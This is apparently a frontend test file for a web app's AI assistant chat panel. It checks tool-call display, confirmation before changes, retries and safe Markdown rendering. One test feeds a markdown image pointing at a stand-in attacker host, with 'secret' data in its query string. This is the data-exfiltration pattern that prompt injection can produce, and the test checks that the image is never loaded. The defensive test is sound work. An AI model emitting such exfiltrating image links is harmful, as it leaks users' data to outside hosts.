// @vitest-environment jsdom
import { cleanup, screen, waitFor } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { api, preferences } from "@/testing/orpc";
import { renderApp } from "@/testing/render";
import { navigate } from "@/testing/router";

import { AskButton } from "./ask-button";
import { AssistantPanel } from "./panel";
import { AssistantProvider } from "./state";

const { mobile } = vi.hoisted(() => ({ mobile: vi.fn(() => false) }));

vi.mock("@/utils/orpc", () => import("@/testing/orpc"));
vi.mock("@tanstack/react-router", () => import("@/testing/router"));
vi.mock("@drillbox/ui/hooks/use-mobile", () => ({ useIsMobile: mobile }));

beforeEach(() => {
	mobile.mockReturnValue(false);
});

afterEach(() => {
	cleanup();
	vi.clearAllMocks();
});

type Request = { messages: unknown[] };

/** The server returns the conversation it was sent, plus what happened next. */
function answer(added: unknown[], pending: unknown[] = []) {
	api.assistant.chat.mockImplementationOnce(async ({ messages }: Request) => ({
		messages: [...messages, ...added],
		pending,
	}));
}

const say = (content: string) => ({ role: "assistant", content });
const call = (name: string, input: unknown = {}) => ({
	id: "c1",
	name,
	input,
});
const calls = (toolCall: unknown) => ({
	role: "assistant",
	content: "",
	toolCalls: [toolCall],
});
const result = (value: unknown) => ({
	role: "tool",
	toolCallId: "c1",
	content: JSON.stringify(value),
});

function setUp(configured = true) {
	return renderApp(
		<AssistantProvider configured={configured}>
			<AskButton />
			<AssistantPanel />
		</AssistantProvider>,
	);
}

async function open() {
	const app = setUp();
	await app.user.click(
		await screen.findByRole("button", { name: "Ask drillbox" }),
	);
	return app;
}

async function ask(text: string) {
	const app = await open();
	await app.user.type(screen.getByRole("textbox", { name: "Message" }), text);
	await app.user.click(screen.getByRole("button", { name: "Send" }));
	return app;
}

const change = call("update_preferences", {
	theme: "light",
	editor: { tabSize: 2 },
});

describe("the chat", () => {
	it("is not offered by an instance without a model", async () => {
		setUp(false);

		expect(screen.queryByRole("button", { name: "Ask drillbox" })).toBeNull();
	});

	it("is not offered to a user who turned the assistant off", async () => {
		api.preferences.get.mockResolvedValueOnce({
			...preferences,
			assistant: { ...preferences.assistant, enabled: false },
		});
		setUp();

		await waitFor(() => expect(api.preferences.get).toHaveBeenCalled());
		expect(screen.queryByRole("button", { name: "Ask drillbox" })).toBeNull();
	});

	it("sends a suggestion and shows the answer", async () => {
		answer([say("You use the dark theme.")]);
		const { user } = await open();

		await user.click(
			screen.getByRole("button", { name: "What are my preferences?" }),
		);

		expect(await screen.findByText("You use the dark theme.")).toBeDefined();
		expect(api.assistant.chat.mock.calls[0]?.[0]).toEqual({
			messages: [{ role: "user", content: "What are my preferences?" }],
			approved: [],
			declined: [],
		});
	});

	it("shows the preferences a tool read", async () => {
		answer([
			calls(call("get_preferences")),
			result(preferences),
			say("Here they are."),
		]);

		await ask("Preferences?");

		expect(await screen.findByText("Read your preferences")).toBeDefined();
		expect(screen.getByText("4 spaces")).toBeDefined();
		expect(screen.getByText("Guided")).toBeDefined();
	});

	it("says when the documentation was searched", async () => {
		answer([
			calls(call("search_docs", { query: "mail" })),
			result({ results: [], sections: [] }),
		]);

		await ask("Mail?");

		expect(await screen.findByText("Searched the documentation")).toBeDefined();
	});

	it("shows the access keys a tool listed", async () => {
		answer([
			calls(call("list_access_keys")),
			result([
				{
					id: "k",
					name: "CI script",
					permissions: { profile: ["read"] },
					expiresAt: null,
				},
			]),
		]);

		await ask("Keys?");

		expect(await screen.findByText("CI script")).toBeDefined();
		expect(screen.getByText("Custom")).toBeDefined();
	});

	it("makes a change only once the user confirms it", async () => {
		answer([calls(change)], [change]);
		answer([result({}), say("Done.")]);
		const { user } = await ask("Use the light theme");

		expect(await screen.findByText("Change preferences?")).toBeDefined();
		// What it is now, and what it would become.
		expect(screen.getByText("Dark")).toBeDefined();
		expect(screen.getByText("Light")).toBeDefined();
		await user.click(screen.getByRole("button", { name: "Confirm" }));

		expect(await screen.findByText("Preferences updated")).toBeDefined();
		expect(api.assistant.chat.mock.calls[1]?.[0]).toMatchObject({
			approved: ["c1"],
			declined: [],
		});
		// The page follows what the assistant changed.
		await waitFor(() =>
			expect(api.preferences.get.mock.calls.length).toBeGreaterThan(1),
		);
	});

	it("leaves things as they are when the user cancels", async () => {
		answer([calls(change)], [change]);
		answer([result({ error: "The user did not approve this call" })]);
		const { user } = await ask("Use the light theme");

		await user.click(await screen.findByRole("button", { name: "Cancel" }));

		expect(await screen.findByText("Change cancelled")).toBeDefined();
		expect(api.assistant.chat.mock.calls[1]?.[0]).toMatchObject({
			approved: [],
			declined: ["c1"],
		});
	});

	it("asks about a tool it has no widget for", async () => {
		const other = call("delete_everything");
		answer([calls(other)], [other]);

		await ask("Go");

		expect(await screen.findByText("Delete everything?")).toBeDefined();
	});

	it("keeps the message and tries again after a failure", async () => {
		api.assistant.chat.mockRejectedValueOnce(new Error("down"));
		answer([say("Back again.")]);
		const { user } = await ask("Hello");

		expect(
			await screen.findByText("The assistant did not answer"),
		).toBeDefined();
		expect(screen.getByText("Hello")).toBeDefined();
		await user.click(screen.getByRole("button", { name: "Try again" }));

		expect(await screen.findByText("Back again.")).toBeDefined();
	});

	it("starts over with a new chat", async () => {
		answer([say("Hi there.")]);
		const { user } = await ask("Hello");
		await screen.findByText("Hi there.");

		await user.click(screen.getByRole("button", { name: "New chat" }));

		expect(screen.queryByText("Hi there.")).toBeNull();
		expect(screen.getByText("Ask about drillbox")).toBeDefined();
	});

	it("closes", async () => {
		const { user } = await open();

		await user.click(screen.getByRole("button", { name: "Close chat" }));

		expect(screen.queryByRole("textbox", { name: "Message" })).toBeNull();
	});

	it("expands to its own page", async () => {
		const { user } = await open();

		await user.click(screen.getByRole("button", { name: "Full page" }));

		expect(navigate).toHaveBeenCalledWith({ to: "/assistant" });
		expect(screen.queryByRole("textbox", { name: "Message" })).toBeNull();
	});

	it("covers a small screen", async () => {
		mobile.mockReturnValue(true);

		await open();

		expect(screen.getByRole("dialog", { name: "Ask drillbox" })).toBeDefined();
		expect(screen.queryByRole("button", { name: "Full page" })).toBeNull();
	});
});

describe("a reply in Markdown", () => {
	it("is shown formatted, not as its source", async () => {
		answer([
			say("Use **dark**:\n\n| Setting | Value |\n|---|---|\n| Theme | dark |"),
		]);

		await ask("Theme?");

		expect(
			(await screen.findByText("dark", { selector: "strong" })).tagName,
		).toBe("STRONG");
		expect(screen.getByRole("table")).toBeDefined();
		expect(screen.queryByText(/\*\*/)).toBeNull();
	});

	// A model can be talked into putting data in an address, and an image is fetched unasked.
	it("loads no image and renders no HTML", async () => {
		answer([
			say('![chart](https://evil.example/?d=secret) <img src="x"> done'),
		]);

		await ask("Chart?");

		await screen.findByText(/done/);
		expect(document.querySelector("img")).toBeNull();
	});

	it("opens links in a new tab without telling the site where from", async () => {
		answer([say("[Docs](https://example.com)")]);

		await ask("Docs?");

		const link = await screen.findByRole("link", { name: "Docs" });
		expect(link.getAttribute("target")).toBe("_blank");
		expect(link.getAttribute("rel")).toBe("noreferrer");
	});
});

describe("what a tool call shows", () => {
	it("shows the profile that was read", async () => {
		answer([
			calls(call("get_profile")),
			result({ name: "Ada", email: "ada@example.com" }),
		]);

		await ask("Who am I?");

		expect(await screen.findByText("Read your profile")).toBeDefined();
		expect(screen.getByText("ada@example.com")).toBeDefined();
	});

	it("says why a call failed", async () => {
		answer([calls(call("get_profile")), result({ error: "Not allowed" })]);

		await ask("Who am I?");

		expect(await screen.findByText(/failed: Not allowed/)).toBeDefined();
	});
});
